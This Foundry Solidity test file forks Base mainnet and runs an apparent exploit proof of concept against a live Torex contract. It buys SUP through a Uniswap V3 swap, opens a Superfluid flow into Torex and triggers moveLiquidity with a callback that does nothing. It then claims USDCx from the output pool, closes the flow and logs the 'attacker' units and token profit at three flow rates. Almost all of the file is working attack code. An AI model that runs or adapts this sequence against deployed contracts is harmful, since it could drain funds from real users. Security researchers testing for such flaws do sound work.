// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import { Test } from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; }
interface IUniV3 {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data) external returns (int256, int256);
}
interface ICFA {
    function createFlow(address token, address sender, address receiver, int96 flowRate, bytes calldata userData) external returns (bool);
    function deleteFlow(address token, address sender, address receiver, bytes calldata userData) external returns (bool);
}
interface ITorex {
    function moveLiquidity(bytes calldata moverData) external returns (uint256,uint256,uint256,uint256,uint256,uint256);
    function estimateApprovalRequired(int96 flowRate) external view returns (uint256);
    function getLiquidityEstimations() external view returns (uint256,uint256,uint256,uint256);
}
interface IGDA {
    function claimAll(address memberAddr) external returns (bool);
    function getTotalUnits() external view returns (uint128);
    function getUnits(address memberAddr) external view returns (uint128);
}

contract SiblingDc6eTest is Test {
    address constant TOREX = 0xdc6Ed4fE13280B8257267162a32526078a3dEFa5;
    address constant OUT_POOL = 0x3Fe0f8813233154bc087FCa7290aA1fd4D6755A4;
    address constant SUP = 0xa69f80524381275A7fFdb3AE01c54150644c8792;
    address constant USDCX = 0xD04383398dD2426297da660F9CCA3d439AF9ce1b;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant SUP_WETH_POOL = 0xc4838FbEef72Ba0719A4C4F1eFEec68991b74A20;
    address constant CFA = 0xcfA132E353cB4E398080B9700609bb008eceB125;
    uint160 constant MIN_SQRT_RATIO = 4295128739;

    receive() external payable {}

    function setUp() public {
        vm.createSelectFork("https://mainnet.base.org", 77013600);
    }

    function moveLiquidityCallback(address, address, uint256, uint256, bytes calldata) external pure returns (bool) {
        return true;
    }
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == SUP_WETH_POOL, "pool");
        if (amount0Delta > 0) IERC20(WETH).transfer(msg.sender, uint256(amount0Delta));
        if (amount1Delta > 0) IERC20(SUP).transfer(msg.sender, uint256(amount1Delta));
    }
    function _buySup(uint256 wethIn) internal returns (uint256) {
        IWETH(WETH).deposit{value: wethIn}();
        uint256 beforeSup = IERC20(SUP).balanceOf(address(this));
        IUniV3(SUP_WETH_POOL).swap(address(this), true, int256(wethIn), MIN_SQRT_RATIO + 1, "");
        return IERC20(SUP).balanceOf(address(this)) - beforeSup;
    }

    function _run(int96 rate, uint256 buyEth) internal {
        vm.deal(address(this), 10 ether);
        uint256 supBefore = IERC20(SUP).balanceOf(address(this));
        uint256 supBought = _buySup(buyEth);
        (uint256 inAmt, uint256 minOut, uint256 dur, ) = ITorex(TOREX).getLiquidityEstimations();
        emit log_named_uint("inAmount before", inAmt);
        emit log_named_uint("minOut before", minOut);
        emit log_named_uint("duration", dur);
        uint256 approveReq = ITorex(TOREX).estimateApprovalRequired(rate);
        emit log_named_uint("estimateApprovalRequired", approveReq);
        IERC20(SUP).approve(TOREX, type(uint256).max);
        bool ok = ICFA(CFA).createFlow(SUP, address(this), TOREX, rate, "");
        require(ok, "createFlow");
        emit log_named_uint("units attacker", IGDA(OUT_POOL).getUnits(address(this)));
        emit log_named_uint("totalUnits", IGDA(OUT_POOL).getTotalUnits());
        emit log_named_uint("sup after flow", IERC20(SUP).balanceOf(address(this)));
        uint256 usdcBefore = IERC20(USDCX).balanceOf(address(this));
        uint256 supBeforeMove = IERC20(SUP).balanceOf(address(this));
        (, , , , uint256 outAmount, uint256 actualOut) = ITorex(TOREX).moveLiquidity("");
        emit log_named_uint("move outAmount", outAmount);
        emit log_named_uint("move actualOut", actualOut);
        emit log_named_uint("sup after move", IERC20(SUP).balanceOf(address(this)));
        require(IGDA(OUT_POOL).claimAll(address(this)), "claimAll");
        uint256 usdcGain = IERC20(USDCX).balanceOf(address(this)) - usdcBefore;
        emit log_named_uint("USDCx claimed", usdcGain);
        bool del = ICFA(CFA).deleteFlow(SUP, address(this), TOREX, "");
        require(del, "deleteFlow");
        emit log_named_uint("sup final", IERC20(SUP).balanceOf(address(this)));
        emit log_named_int("sup delta vs before buy", int256(IERC20(SUP).balanceOf(address(this))) - int256(supBefore));
        emit log_named_uint("sup bought", supBought);
        emit log_named_uint("sup before move", supBeforeMove);
    }

    function test_sibling_1e15() public { _run(int96(1e15), 0.0002 ether); }
    function test_sibling_1e16() public { _run(int96(1e16), 0.0003 ether); }
    function test_sibling_1e17() public { _run(int96(1e17), 0.003 ether); }
}
